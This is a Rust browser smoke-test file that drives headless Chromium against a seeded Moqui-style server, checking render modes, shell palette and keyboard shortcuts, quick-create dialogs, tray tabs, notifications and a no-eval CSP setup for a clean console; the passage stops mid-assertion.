/*
 * This software is in the public domain under CC0 1.0 Universal plus a
 * Grant of Patent License.
 *
 * To the extent possible under law, the author(s) have dedicated all
 * copyright and related and neighboring rights to this software to the
 * public domain worldwide. This software is distributed without any
 * warranty.
 *
 * You should have received a copy of the CC0 Public Domain Dedication
 * along with this software (see the LICENSE.md file). If not, see
 * <http://creativecommons.org/publicdomain/zero/1.0/>.
 */

//! Gate 3 browser smoke: headless Chromium over the DevTools Protocol (`common/cdp.rs`) against the seeded server of `gate3.rs`.
//!
//! Each kept mode is loaded in the browser: `html` (with `moqui-html.js`), `html-print`, `text`, `csv` and `xml` (fetched by the page),
//! server-merged `qvt` through the `/qapps` shell, and server-static `qvt` with its `/actions` package. Each page must render its fixture
//! content with a clean console: no uncaught exception, no `console.error` or `console.warn`, and no error or warning log entry (a failed
//! request is one). The client features the macros bind are driven as a user would: dialogs, click to edit, a background submit, the
//! column picker, a form post with the session token, Quasar menus and popups, the lazy Chart.js and Mermaid, and the pages and sort of a
//! form-list. The server-static compatibility report, and the fixture's clean verdict in it, is `it::qvt_report`.
//!
//! The browser is `screen-facade/pdf@chromium-path`, else `runtime/chromium`, else an installed Chromium, Google Chrome or Edge. A missing binary fails.

#![cfg(all(unix, feature = "embedded-postgres", feature = "axum"))]

mod common;

// the example component loads with the repository runtime; link its tool factory as the moqui binary does
use example as _;
// the dev-aide component, linked into a dev instance by the Workspace smoke
#[cfg(feature = "devtools")]
use dev_aide as _;

use std::time::Duration;

use common::cdp::{Browser, Problem};
use common::{start, start_with, start_with_conf, start_with_data, FIXTURE};

const WAIT: Duration = Duration::from_secs(30);

/// Records every `fetch` of the page with its answer, as `window.__gate.fetches`.
const FETCH_SPY: &str = r#"(() => {
    if (window.__gate) return true;
    window.__gate = { fetches: [] };
    const original = window.fetch.bind(window);
    window.fetch = (input, init) => original(input, init).then((response) => {
        const url = String((input && input.url) || input);
        const method = (init && init.method) || (input && input.method) || "GET";
        // the fields a form posted, for a check of what a request carried
        const body = init && init.body;
        const sent = body && typeof body.entries === "function" ? Array.from(body.entries()).map(([key, value]) => key + "=" + value)
            : typeof body === "string" ? body.split("&").map((pair) => { try { return decodeURIComponent(pair.replace(/\+/g, " ")); } catch (err) { return pair; } }) : [];
        // an aborted request has no body to note
        response.clone().text().then((body) => window.__gate.fetches.push({ url, method, status: response.status, body, sent }), () => {});
        return response;
    });
    return true;
})()"#;

/// The first visible element among `selector` whose trimmed text, or its last line (after the ligature of a Material icon), is `text`,
/// ignoring case (`innerText` follows `text-transform`, and Quasar buttons are upper case).
fn by_text(selector: &str, text: &str) -> String {
    let text = text.to_lowercase();
    format!(
        "Array.from(document.querySelectorAll({selector:?})).find((el) => {{ if (el.offsetParent === null || !el.innerText) return false; \
         const shown = el.innerText.trim().toLowerCase(); return shown === {text:?} || shown.split('\\n').pop().trim() === {text:?}; }})"
    )
}

fn assert_clean(browser: &mut Browser, page: &str) {
    let problems: Vec<Problem> = browser.take_problems();
    assert!(problems.is_empty(), "{page}: the console is not clean: {problems:#?}");
}

/// The answer of the last recorded fetch whose URL contains `part`, once there is one.
fn fetched(browser: &mut Browser, what: &str, part: &str) -> serde_json::Value {
    browser.wait_for(
        what,
        &format!("window.__gate.fetches.filter((f) => f.url.indexOf({part:?}) >= 0).slice(-1)[0] || null"),
        WAIT,
    )
}

fn sign_in(browser: &mut Browser, base: &str) {
    browser.navigate(&format!("{base}/Login"));
    browser.eval(
        "(() => { const form = document.getElementById('login_form'); form.username.value = 'john.doe'; \
         form.password.value = 'moqui'; form.requestSubmit(); return true; })()",
    );
    browser.wait_event("Page.loadEventFired", WAIT);
    browser.wait_for(
        "signed in",
        "location.pathname !== '/Login' && document.readyState === 'complete'",
        WAIT,
    );
    assert_clean(browser, "/Login");
}

#[test]
fn the_server_merged_modes_render_in_chromium_with_a_clean_console() {
    if !crate::common::own_process() {
        return;
    }
    let gate = start("browser");
    let base = format!("http://{}", gate.server.address());
    let mut browser = Browser::launch();
    sign_in(&mut browser, &base);
    html_fixture(&mut browser, &base);
    html_widgets(&mut browser, &base);
    print_and_text_modes(&mut browser, &base);
    qapps_fixture(
        &mut browser,
        &base,
        &gate,
        "Posted from Chromium",
        ("AUTHZA_CREATE", "Create"),
    );
    qapps_widgets(&mut browser, &base);
}

#[test]
fn server_static_qvt_renders_in_chromium_with_its_actions_data() {
    if !crate::common::own_process() {
        return;
    }
    let gate = start_with("browser-static", true);
    let base = format!("http://{}", gate.server.address());
    let mut browser = Browser::launch();
    sign_in(&mut browser, &base);
    static_fixture(&mut browser, &base);
    qapps_fixture(
        &mut browser,
        &base,
        &gate,
        "System App (via root screen)",
        ("AUTHZA_VIEW", "View"),
    );
    static_list(&mut browser, &base);
}

/// With `moqui_conf__webapp_list__webapp__WEBROOT__qvt_static_only=true` the page loads Vue without its compiler, and a policy of `script-src 'self'` (no `unsafe-eval`, no inline
/// script) holds: the shell and the components run their precompiled render functions and the static screen its server-compiled one.
#[test]
fn server_static_qvt_runs_on_the_runtime_build_under_a_policy_without_eval() {
    if !crate::common::own_process() {
        return;
    }
    let gate = start_with_conf(
        "browser-runtime",
        r#"<webapp-list><webapp name="webroot">
            <response-header type="screen-render" name="Content-Security-Policy" value="frame-ancestors 'none'; form-action 'self'; script-src 'self'"/>
        </webapp></webapp-list>"#,
        &[("moqui_conf__webapp_list__webapp__WEBROOT__qvt_static_only", "true")],
    );
    let base = format!("http://{}", gate.server.address());
    let mut browser = Browser::launch();
    // the screen first, so the login goes back to it: every screen this page shows must be server-static, and the app list is not
    let page = format!("{base}/qapps/GateStaticList");
    browser.navigate(&page);
    browser.wait_for(
        "the login page",
        "location.pathname === '/Login' && document.readyState === 'complete'",
        WAIT,
    );
    browser.eval(
        "(() => { const form = document.getElementById('login_form'); form.username.value = 'john.doe'; \
         form.password.value = 'moqui'; form.requestSubmit(); return true; })()",
    );
    browser.wait_event("Page.loadEventFired", WAIT);
    browser.wait_for("the list", "/1-20 \\/ \\d+/.test(document.body.innerText)", WAIT);
    assert_eq!(
        browser.eval("!!document.querySelector('script[src*=\"vue.runtime.global.prod.js\"]') && !document.querySelector('script[src*=\"vue.global.prod.js\"]')"),
        true
    );
    // the shell drew its menu and toolbar, and the list its rows
    let text = browser.eval("document.body.innerText");
    let text = text.as_str().unwrap();
    assert!(
        text.contains("Enumerations of john.doe") && text.contains("Static List"),
        "{text}"
    );
    assert_clean(&mut browser, &page);
}

#[test]
fn a_notification_sent_on_the_server_shows_in_the_html_and_qapps_pages() {
    if !crate::common::own_process() {
        return;
    }
    let gate = start("browser-notify");
    let base = format!("http://{}", gate.server.address());
    let mut browser = Browser::launch();
    // not signed in: the login page names no endpoint and opens no socket
    browser.navigate(&format!("{base}/Login"));
    browser.wait_for("moqui-html.js bound the page", "!!window.moqui", WAIT);
    assert_eq!(
        browser.eval("!document.querySelector('meta[name=moqui-notify]') && !window.moqui.notificationSocket"),
        true
    );
    assert_clean(&mut browser, "/Login before sign in");
    sign_in(&mut browser, &base);
    let user_id = user_id_of(&gate, "john.doe");

    // html: a toast from moqui-html.js
    browser.navigate(&format!("{base}/apps{FIXTURE}.html?artifactGroupId=SYSTEM_APP"));
    browser.wait_for(
        "the notification socket is open",
        "!!(window.moqui && moqui.notificationSocket && moqui.notificationSocket.readyState === 1)",
        WAIT,
    );
    let shown = notify_until_shown(
        &mut browser,
        &gate,
        &user_id,
        "Html",
        "Array.from(document.querySelectorAll('#toasts .alert')).map((el) => el.textContent).find((text) => text.indexOf('Gate note Html') >= 0) || null",
    );
    assert!(shown.contains("Gate note Html"), "{shown}");
    assert_eq!(
        browser.eval("!!document.querySelector('#toasts .alert[data-type=success] a[href=\"/qapps/System\"]')"),
        true
    );
    assert_clean(&mut browser, "html notification");

    // qvt: a Quasar notify from the WebrootVue client, and the notification history of the shell
    browser.navigate(&format!("{base}/qapps{FIXTURE}?artifactGroupId=SYSTEM_APP"));
    browser.wait_for(
        "the notification socket is open",
        "!!(window.moqui && moqui.webrootVue && moqui.webrootVue.notificationClient && moqui.webrootVue.notificationClient.webSocket \
         && moqui.webrootVue.notificationClient.webSocket.readyState === 1)",
        WAIT,
    );
    let shown = notify_until_shown(
        &mut browser,
        &gate,
        &user_id,
        "Qvt",
        "Array.from(document.querySelectorAll('.q-notification')).map((el) => el.innerText).find((text) => text.indexOf('Gate note Qvt') >= 0) || null",
    );
    assert!(shown.contains("Gate note Qvt"), "{shown}");
    assert_eq!(
        browser.eval(
            "moqui.webrootVue.notifyHistoryList.some((item) => String(item.message).indexOf('Gate note Qvt') >= 0)"
        ),
        true
    );
    assert_clean(&mut browser, "qvt notification");
}

/// A key with modifiers (CDP: 1 Alt, 2 Ctrl, 4 Meta, 8 Shift) as a keydown that types nothing, then its keyup.
fn key_chord(browser: &mut Browser, key: &str, code: &str, key_code: i64, modifiers: i64) {
    for kind in ["rawKeyDown", "keyUp"] {
        browser.call(
            "Input.dispatchKeyEvent",
            serde_json::json!({"type": kind, "key": key, "code": code, "windowsVirtualKeyCode": key_code, "modifiers": modifiers}),
        );
    }
    browser.pump(Duration::from_millis(150));
}

fn ctrl_k(browser: &mut Browser) {
    key_chord(browser, "k", "KeyK", 75, 2);
}

/// Replace the palette's text: select what is there, then type over it.
fn palette_text(browser: &mut Browser, text: &str) {
    browser.eval("(() => { const input = document.getElementById('m-palette-input'); input.focus(); input.select(); return true; })()");
    browser.type_text(text);
}

/// The text of the palette's rows, once one has `shown`.
fn palette_row(browser: &mut Browser, what: &str, shown: &str) -> String {
    let found = browser.wait_for(
        what,
        &format!(
            "Array.from(document.querySelectorAll('#m-palette .q-item')).map((el) => el.innerText).find((text) => text.indexOf({shown:?}) >= 0) || null"
        ),
        WAIT,
    );
    found.as_str().unwrap_or_default().to_string()
}

/// The suite shell of `/qapps` (IronStone impl-drawers-commons M1) over the gallery's shell providers, without BOSS: the
/// launcher (to the AppList) and the app title, Ctrl+K and the palette (a screen by title, the gallery's palette source by its `~` prefix,
/// `:` and Enter to open), the `+` menu and the quick-create dialog with the screen context's record, closing when its form
/// submits, and the keys (`?` and the gallery's `g w`). Comms' counters and tray tabs, none of BOSS's. The console
/// stays clean. With `MOQUI_SHELL_SHOTS=<dir>` it saves PNGs of the header with the palette and the `+` menu open, light
/// and dark, 1280 and 390 px wide.
#[test]
fn the_suite_shell_palette_quick_create_and_keys_work_in_chromium() {
    if !crate::common::own_process() {
        return;
    }
    let gate = start("browser-shell");
    let base = format!("http://{}", gate.server.address());
    let mut browser = Browser::launch();
    sign_in(&mut browser, &base);
    let detail = format!("{base}/qapps/gallery/Detail?enumId=STT_INTERNAL_QUASAR");
    browser.navigate(&detail);
    browser.wait_for(
        "the shell data",
        "!!(window.moqui && moqui.webrootVue && moqui.webrootVue.shellData && moqui.webrootVue.shellData.apps.some((app) => app.name === 'gallery'))",
        WAIT,
    );
    browser.wait_for(
        "the record of the screen context",
        "(moqui.webrootVue.screenRecord || {}).id === 'STT_INTERNAL_QUASAR'",
        WAIT,
    );
    browser.eval(FETCH_SPY);
    // the header: the current app's title, the launcher (the AppList), Search; no tray, counters, Mail or Messages without BOSS's
    // theme values, and the notify history stays
    let header = browser.eval("document.getElementById('top').innerText");
    assert!(header.as_str().unwrap().contains("Gallery"), "{header}");
    // the breadcrumbs are the path from the app root: not Applications, nor the app title the header shows
    browser.wait_for(
        "the breadcrumbs",
        "(document.getElementById('m-breadcrumbs') || {}).innerText !== undefined && document.getElementById('m-breadcrumbs').innerText.indexOf('Detail') >= 0",
        WAIT,
    );
    let crumbs = browser.eval("document.getElementById('m-breadcrumbs').innerText");
    let crumbs = crumbs.as_str().unwrap_or_default();
    assert!(
        !crumbs.contains("Applications") && !crumbs.contains("Gallery"),
        "{crumbs}"
    );
    // Comms is a framework component (basic-comms), so its counters (chat, mail, missed calls) and its tray tabs (Chat and
    // the Dialer) are there without BOSS; BOSS's own (Today, the notifications tab) are not.
    assert_eq!(
        browser.eval(
            "JSON.stringify({launcher: !!document.getElementById('m-launcher'), search: !!document.getElementById('m-search'), \
             counters: [...document.querySelectorAll('[id^=m-counter-]')].map((el) => el.id), tray: !!document.getElementById('m-tray'), \
             trayTabs: (moqui.webrootVue.trayTabs || []).map((tab) => tab.name || tab.id || tab.title)})"
        ),
        "{\"launcher\":true,\"search\":true,\"counters\":[\"m-counter-chat\",\"m-counter-email\",\"m-counter-calls\"],\
         \"tray\":false,\"trayTabs\":[\"Chat\",\"Dialer\"]}"
    );
    // the launcher opens the AppList, and back is the record again
    browser.click("the launcher", "document.getElementById('m-launcher')");
    browser.wait_for(
        "the AppList",
        "location.pathname === '/qapps/AppList' && moqui.webrootVue.loading === 0",
        WAIT,
    );
    browser.eval("history.back(), true");
    browser.wait_for(
        "the record again",
        "location.pathname === '/qapps/gallery/Detail' && moqui.webrootVue.loading === 0 \
         && (moqui.webrootVue.screenRecord || {}).id === 'STT_INTERNAL_QUASAR'",
        WAIT,
    );

    // the app title opens the menu of the app's top-level screens, the menu the app-root breadcrumb had
    browser.click("the app screens", "document.getElementById('m-app-screens')");
    browser.wait_for(
        "the top-level screens",
        "!!document.querySelector('.q-menu') && document.querySelector('.q-menu').innerText.indexOf('Detail') >= 0 \
         && document.querySelector('.q-menu').innerText.indexOf('Widgets') >= 0",
        WAIT,
    );
    browser.press("Escape");
    browser.wait_for("the app screens closed", "!document.querySelector('.q-menu')", WAIT);

    // Ctrl+K: the palette with its input focused; a screen by its title
    ctrl_k(&mut browser);
    browser.wait_for(
        "the palette",
        "!!document.getElementById('m-palette') && document.activeElement && document.activeElement.id === 'm-palette-input'",
        WAIT,
    );
    browser.type_text("widget");
    let row = palette_row(&mut browser, "the Widgets screen", "Widgets");
    assert!(row.contains("Gallery"), "the app is the subtitle: {row}");
    palette_row(&mut browser, "the gallery's palette action", "Open the widget gallery");
    // the gallery's palette source by its prefix: shellSearch with its group only
    palette_text(&mut browser, "~Quasar");
    palette_row(
        &mut browser,
        "a row of the gallery's palette source",
        "Internal Applications - Quasar",
    );
    let searched = fetched(&mut browser, "the palette search", "/shellSearch");
    let url = searched["url"].as_str().unwrap();
    assert!(
        url.contains("groups=GalleryEnumerations") && url.contains("text=Quasar"),
        "{url}"
    );
    assert_eq!(searched["status"], 200, "{searched}");
    assert_eq!(
        browser.eval("Array.from(document.querySelectorAll('#m-palette .q-item__label--header')).map((el) => el.innerText.trim()).join('|')"),
        "Enumerations"
    );
    // : is the screens alone, and Enter opens the first
    palette_text(&mut browser, ":widgets");
    palette_row(&mut browser, "the Widgets screen alone", "Widgets");
    browser.press("Enter");
    browser.wait_for(
        "the Widgets screen",
        "location.pathname === '/qapps/gallery/Widgets'",
        WAIT,
    );
    browser.wait_for("the palette closed", "!document.getElementById('m-palette')", WAIT);
    assert_clean(&mut browser, "the palette");

    // the + menu on a record: the gallery's kind; its dialog gets the record of the screen context and closes on save
    browser.navigate(&detail);
    browser.wait_for(
        "the record of the screen context",
        "!!(moqui.webrootVue && moqui.webrootVue.shellData && (moqui.webrootVue.screenRecord || {}).id === 'STT_INTERNAL_QUASAR')",
        WAIT,
    );
    browser.eval(FETCH_SPY);
    browser.click("the + menu", "document.getElementById('m-quick-create-menu')");
    browser.click(
        "the gallery's quick-create kind",
        &by_text(".q-menu .q-item", "Gallery note"),
    );
    browser.wait_for(
        "the quick-create dialog with the record",
        "!!document.getElementById('m-quick-create') && document.getElementById('m-quick-create').innerText.indexOf('On moqui.basic.Enumeration STT_INTERNAL_QUASAR') >= 0",
        WAIT,
    );
    assert_eq!(
        browser.eval("moqui.webrootVue.assistReach.join(',')"),
        "m-canvas,m-quick-create"
    );
    browser.click("the note field", "document.querySelector('#m-quick-create textarea')");
    browser.type_text("From the gate");
    browser.click("Save", &by_text("#m-quick-create button", "Save"));
    browser.wait_for(
        "the note's message",
        "Array.from(document.querySelectorAll('.q-notification')).some((el) => el.innerText.indexOf('the note would be saved on moqui.basic.Enumeration STT_INTERNAL_QUASAR') >= 0)",
        WAIT,
    );
    browser.wait_for("the dialog closed", "!document.getElementById('m-quick-create')", WAIT);
    let posted = fetched(&mut browser, "the note post", "/saveNote");
    assert_eq!(posted["status"], 200, "{posted}");
    assert!(
        posted["sent"].to_string().contains("recordId=STT_INTERNAL_QUASAR"),
        "{posted}"
    );
    assert_clean(&mut browser, "quick create");

    // the keys: ? lists them, with the gallery's own; g then w goes to the widgets
    browser.eval("document.activeElement && document.activeElement.blur && document.activeElement.blur(), true");
    key_chord(&mut browser, "?", "Slash", 191, 8);
    browser.wait_for(
        "the keys overlay",
        "!!document.getElementById('m-keys-help') && document.getElementById('m-keys-help').innerText.indexOf('Go to the widgets') >= 0",
        WAIT,
    );
    browser.press("Escape");
    browser.wait_for("the overlay closed", "!document.getElementById('m-keys-help')", WAIT);
    browser.eval("document.activeElement && document.activeElement.blur && document.activeElement.blur(), true");
    key_chord(&mut browser, "g", "KeyG", 71, 0);
    key_chord(&mut browser, "w", "KeyW", 87, 0);
    browser.wait_for(
        "g w went to the widgets",
        "location.pathname === '/qapps/gallery/Widgets'",
        WAIT,
    );
    assert_clean(&mut browser, "the keys");

    if let Some(dir) = std::env::var_os("MOQUI_SHELL_SHOTS") {
        shell_shots(&mut browser, &detail, std::path::Path::new(&dir));
    }
}

/// A `.qvue` screen that the theme and the provider name without its extension (the gallery's QuickTask, `render-modes="qvue"`)
/// loads as qvue in a tray tab and in the quick-create dialog: `moqui.loadComponent` asks for `.qvt` with `X-Moqui-Client-Modes`
/// and the server answers the qvue. The component reads its own query and path through `inject: ["mScreen"]`, the tray's
/// `shellCounts` refresh calls its `shellRefresh()` instead of mounting it again (what was typed stays), and its Discard asks with
/// `$q.dialog` (Quasar's Dialog plugin).
#[test]
fn a_qvue_screen_loads_in_the_tray_and_quick_create_and_refreshes_in_place_in_chromium() {
    if !crate::common::own_process() {
        return;
    }
    let gate = start_with_data(
        "browser-qvue",
        r#"<entity-facade-xml type="seed">
            <moqui.screen.ScreenThemeResource screenThemeId="DEFAULT_QUASAR" sequenceNum="900" resourceTypeEnumId="STRT_TRAY_TODAY" resourceValue="gallery/QuickTask"/>
        </entity-facade-xml>"#,
    );
    let base = format!("http://{}", gate.server.address());
    let mut browser = Browser::launch();
    sign_in(&mut browser, &base);
    let detail = format!("{base}/qapps/gallery/Detail?enumId=STT_INTERNAL_QUASAR");
    browser.navigate(&detail);
    browser.wait_for(
        "the Today counter and the record of the screen context",
        "!!document.getElementById('m-counter-today') && !!moqui.webrootVue.shellData && (moqui.webrootVue.screenRecord || {}).id === 'STT_INTERNAL_QUASAR'",
        WAIT,
    );
    browser.eval(FETCH_SPY);
    browser.click("Today", "document.getElementById('m-counter-today')");
    browser.wait_for(
        "the qvue screen in the tray, with its own path",
        "!!document.querySelector('#m-tray #GalleryTaskStatus') && document.querySelector('#m-tray #GalleryTaskStatus').innerText.indexOf('/apps/gallery/QuickTask · refreshed 0') >= 0",
        WAIT,
    );
    let loaded = fetched(&mut browser, "the tray tab's load", "/apps/gallery/QuickTask.qvt");
    assert_eq!(loaded["status"], 200, "{loaded}");
    // what is typed stays through the refresh of a shellCounts push: the screen refreshes itself
    browser.click(
        "the task field",
        "document.querySelector('#m-tray [id=\"GalleryTask_taskName\"]')",
    );
    browser.type_text("kept");
    browser.eval("moqui.webrootVue.onShellNotification({topic: 'shellCounts', message: {today: 1}}), true");
    browser.wait_for(
        "refreshed in place",
        "document.querySelector('#m-tray #GalleryTaskStatus').innerText.indexOf('refreshed 1') >= 0 \
         && document.querySelector('#m-tray [id=\"GalleryTask_taskName\"]').value === 'kept'",
        WAIT,
    );
    browser.eval("moqui.webrootVue.closeTray(), true");

    // the + menu: the qvue kind gets the record of the screen context from its own query; Discard asks first
    browser.click("the + menu", "document.getElementById('m-quick-create-menu')");
    browser.click("the qvue kind", &by_text(".q-menu .q-item", "Gallery task"));
    browser.wait_for(
        "the qvue screen in the dialog with the record",
        "!!document.getElementById('m-quick-create') && document.getElementById('m-quick-create').innerText.indexOf('On moqui.basic.Enumeration STT_INTERNAL_QUASAR') >= 0",
        WAIT,
    );
    browser.click("Discard", &by_text("#m-quick-create button", "Discard"));
    browser.wait_for(
        "the confirmation of $q.dialog",
        "Array.from(document.querySelectorAll('.q-dialog')).some((el) => el.innerText.indexOf('Discard the task?') >= 0)",
        WAIT,
    );
    browser.click("OK", &by_text(".q-dialog button", "OK"));
    browser.wait_for(
        "the quick-create dialog closed",
        "!document.getElementById('m-quick-create')",
        WAIT,
    );
    // Save posts to the transition under the screen's own path, with the record
    browser.click("the + menu", "document.getElementById('m-quick-create-menu')");
    browser.click("the qvue kind", &by_text(".q-menu .q-item", "Gallery task"));
    browser.wait_for(
        "the qvue screen in the dialog",
        "!!document.querySelector('#m-quick-create [id=\"GalleryTask_taskName\"]')",
        WAIT,
    );
    browser.click(
        "the task field",
        "document.querySelector('#m-quick-create [id=\"GalleryTask_taskName\"]')",
    );
    browser.type_text("From the gate");
    browser.click("Save", &by_text("#m-quick-create button", "Save"));
    browser.wait_for(
        "the task's message",
        "Array.from(document.querySelectorAll('.q-notification')).some((el) => el.innerText.indexOf('the task \"From the gate\" would be saved on moqui.basic.Enumeration STT_INTERNAL_QUASAR') >= 0)",
        WAIT,
    );
    browser.wait_for("the dialog closed", "!document.getElementById('m-quick-create')", WAIT);
    let posted = fetched(&mut browser, "the task post", "/apps/gallery/QuickTask/saveTask");
    assert_eq!(posted["status"], 200, "{posted}");
    assert_clean(&mut browser, "a qvue screen in the tray and quick create");
}

/// The tray panel of the suite shell, with theme values on DEFAULT_QUASAR that name gallery screens as BOSS names its own
/// (`gallery/Panel` for Today, `gallery/Landing` for Notifications, `gallery/List` for Mail, `gallery/Split` for
/// Messages): the counters appear and the notify history goes; Today opens the tray with the Panel archetype inside it, in
/// Assist's reach; a tab is loaded once and kept, the tray stays open across navigation and Esc closes it; a `shellCounts`
/// message sets the badges; below 600 px Mail and Messages are one button, the tray tabs one tray button, the app title gives way
/// to the launcher and nothing overflows. With `MOQUI_SHELL_SHOTS=<dir>` it saves PNGs of the header and of the open tray, light
/// and dark, 1280 and 390 px wide.
#[test]
fn the_suite_shell_tray_shows_the_theme_screens_in_chromium() {
    if !crate::common::own_process() {
        return;
    }
    // below Comms' own values (basic-comms, 301 and up), as an app that names its own screens does
    let gate = start_with_data(
        "browser-tray",
        r#"<entity-facade-xml type="seed">
            <moqui.screen.ScreenThemeResource screenThemeId="DEFAULT_QUASAR" sequenceNum="200" resourceTypeEnumId="STRT_TRAY_TODAY" resourceValue="gallery/Panel"/>
            <moqui.screen.ScreenThemeResource screenThemeId="DEFAULT_QUASAR" sequenceNum="201" resourceTypeEnumId="STRT_TRAY_NOTIFICATIONS" resourceValue="gallery/Landing"/>
            <moqui.screen.ScreenThemeResource screenThemeId="DEFAULT_QUASAR" sequenceNum="202" resourceTypeEnumId="STRT_MAIL_SCREEN" resourceValue="gallery/List"/>
            <moqui.screen.ScreenThemeResource screenThemeId="DEFAULT_QUASAR" sequenceNum="203" resourceTypeEnumId="STRT_MESSAGES_SCREEN" resourceValue="gallery/Split"/>
        </entity-facade-xml>"#,
    );
    let base = format!("http://{}", gate.server.address());
    let mut browser = Browser::launch();
    sign_in(&mut browser, &base);
    let detail = format!("{base}/qapps/gallery/Detail?enumId=STT_INTERNAL_QUASAR");
    browser.navigate(&detail);
    browser.wait_for(
        "the counters",
        "!!document.getElementById('m-counter-today') && !!document.getElementById('m-counter-notifications') \
         && !!document.getElementById('m-counter-email') && !!document.getElementById('m-counter-messages')",
        WAIT,
    );
    // Comms' Chat and Dialer tabs (basic-comms, a framework component) beside the theme's Today and Notifications, and the
    // notify history gives way to the Notifications tab
    assert_eq!(
        browser.eval("!!document.getElementById('m-counter-chat') && !document.querySelector('#top .q-btn i.q-icon[class*=notifications]') \
             && moqui.webrootVue.trayTabs.map((tab) => tab.key).join(',')"),
        "today,chat,notifications,dialer"
    );
    browser.click("Today", "document.getElementById('m-counter-today')");
    browser.wait_for(
        "the Panel archetype in the tray",
        "!!document.getElementById('m-tray') && document.getElementById('m-tray').offsetParent !== null \
         && document.getElementById('m-tray').innerText.indexOf('Overdue') >= 0",
        WAIT,
    );
    assert_eq!(
        browser.eval("moqui.webrootVue.assistReach.join(',')"),
        "m-canvas,m-tray"
    );
    assert_eq!(
        browser.eval("!!document.getElementById('m-canvas').contains(document.getElementById('m-tray')) && Math.round(document.getElementById('m-tray').getBoundingClientRect().width)"),
        400
    );
    // the other tab, then back: Today was loaded once and kept
    browser.click("the Notifications tab", &by_text("#m-tray .q-tab", "Alerts"));
    browser.wait_for(
        "the Landing archetype in the tray",
        "document.getElementById('m-tray').innerText.indexOf('Archetype 3.1') >= 0",
        WAIT,
    );
    browser.eval("(document.querySelectorAll('#m-tray .m-tray-body')[0].firstElementChild.dataset.kept = 'yes'), true");
    browser.click("the Today tab", &by_text("#m-tray .q-tab", "Today"));
    browser.wait_for(
        "Today again, the same content",
        "!!document.querySelector('#m-tray .m-tray-body > [data-kept=yes]') && document.querySelector('#m-tray .m-tray-body > [data-kept=yes]').offsetParent !== null",
        WAIT,
    );
    // a shellCounts message sets the badges
    browser.eval("moqui.webrootVue.onShellNotification({topic: 'shellCounts', message: {today: 4, email: 120, messages: 2, notifications: 0, updates: 9}}), true");
    browser.wait_for(
        "the badges",
        "(document.querySelector('#m-counter-today .q-badge') || {}).innerText === '4' && (document.querySelector('#m-counter-email .q-badge') || {}).innerText === '99+' \
         && (document.querySelector('#m-counter-messages .q-badge') || {}).innerText === '2' && !document.querySelector('#m-counter-notifications .q-badge')",
        WAIT,
    );
    // the tray stays open across navigation; Esc closes it; the Mail and Messages counts are links
    // (a link of the canvas goes through setUrl)
    browser.eval("moqui.webrootVue.setUrl('/qapps/gallery/Landing'), true");
    browser.wait_for(
        "the Landing screen",
        "location.pathname === '/qapps/gallery/Landing' && moqui.webrootVue.loading === 0 \
         && document.getElementById('m-canvas').innerText.indexOf('Archetype 3.1') >= 0",
        WAIT,
    );
    assert_eq!(
        browser.eval("document.getElementById('m-tray').offsetParent !== null"),
        true
    );
    browser.eval("document.activeElement && document.activeElement.blur && document.activeElement.blur(), true");
    browser.press("Escape");
    browser.wait_for(
        "the tray closed",
        "document.getElementById('m-tray').offsetParent === null",
        WAIT,
    );
    // each screen is shown before the next click, so no load is aborted
    browser.click("the Messages count", "document.getElementById('m-counter-messages')");
    browser.wait_for(
        "the Messages screen",
        "location.pathname === '/qapps/gallery/Split' && moqui.webrootVue.loading === 0 \
         && document.getElementById('m-canvas').innerText.indexOf('Archetype 3.8') >= 0",
        WAIT,
    );
    browser.click("the Mail count", "document.getElementById('m-counter-email')");
    browser.wait_for(
        "the Mail screen",
        "location.pathname === '/qapps/gallery/List' && moqui.webrootVue.loading === 0 \
         && document.getElementById('m-canvas').innerText.indexOf('Archetype 3.2') >= 0",
        WAIT,
    );
    // below 600 px Mail and Messages are one button to the mail screen, its badge their sum
    browser.call(
        "Emulation.setDeviceMetricsOverride",
        serde_json::json!({"width": 390, "height": 844, "deviceScaleFactor": 1, "mobile": true}),
    );
    browser
        .eval("moqui.webrootVue.onShellNotification({topic: 'shellCounts', message: {email: 3, messages: 2}}), true");
    browser.wait_for(
        "one mail button",
        "!!document.getElementById('m-counter-mail') && !document.getElementById('m-counter-email') && !document.getElementById('m-counter-messages') \
         && (document.querySelector('#m-counter-mail .q-badge') || {}).innerText === '5'",
        WAIT,
    );
    browser.eval("moqui.webrootVue.setUrl('/qapps/gallery/Landing'), true");
    browser.wait_for(
        "the Landing screen",
        "location.pathname === '/qapps/gallery/Landing' && moqui.webrootVue.loading === 0 \
         && document.getElementById('m-canvas').innerText.indexOf('Archetype 3.1') >= 0",
        WAIT,
    );
    browser.click("the one mail button", "document.getElementById('m-counter-mail')");
    browser.wait_for(
        "the Mail screen",
        "location.pathname === '/qapps/gallery/List' && moqui.webrootVue.loading === 0 \
         && document.getElementById('m-canvas').innerText.indexOf('Archetype 3.2') >= 0",
        WAIT,
    );
    // at 390 px the launcher stands for the app title, Search is an icon, the tray tabs are one tray button (badge their sum)
    // that opens the tray, and nothing in the header overflows
    browser.eval("moqui.webrootVue.onShellNotification({topic: 'shellCounts', message: {today: 2, email: 3, messages: 2, notifications: 1}}), true");
    browser.wait_for(
        "one tray button",
        "!!document.getElementById('m-counter-tray') && !document.getElementById('m-counter-today') && !document.getElementById('m-counter-notifications') \
         && (document.querySelector('#m-counter-tray .q-badge') || {}).innerText === '3'",
        WAIT,
    );
    assert_eq!(
        browser.eval("(() => { const title = document.querySelector('#top .q-toolbar__title'); return !title || title.offsetParent === null; })()"),
        true,
        "no app title below 600 px"
    );
    assert_eq!(
        browser.eval("!document.querySelector('#m-search .q-btn__content .block')"),
        true,
        "Search is an icon"
    );
    // a shell indicator (moqui.shellIndicators, as Maps' "Sharing location" chip) is its icon alone at this width
    browser.eval(
        "moqui.shellIndicators.set('gateSpec', {label: 'Sharing location (2) · sending here', icon: 'sym_o_share_location', \
         tone: 'positive'}), true",
    );
    browser.wait_for(
        "the indicator chip",
        "!!document.getElementById('m-indicator-gateSpec') && document.getElementById('m-indicator-gateSpec').offsetParent !== null \
         && document.querySelector('#m-indicator-gateSpec .m-shell-indicator-label').offsetParent === null",
        WAIT,
    );
    let overflow = browser.eval(
        "(() => { const bar = document.querySelector('#top .q-toolbar'); const right = bar.getBoundingClientRect().right; \
         return Array.from(bar.children).filter((el) => el.offsetParent !== null && el.getBoundingClientRect().right > right + 1).map((el) => el.id || el.className).join(' | ') \
         + (bar.scrollWidth > bar.clientWidth + 1 ? ' scroll ' + bar.scrollWidth + '>' + bar.clientWidth : ''); })()",
    );
    assert_eq!(
        overflow, "",
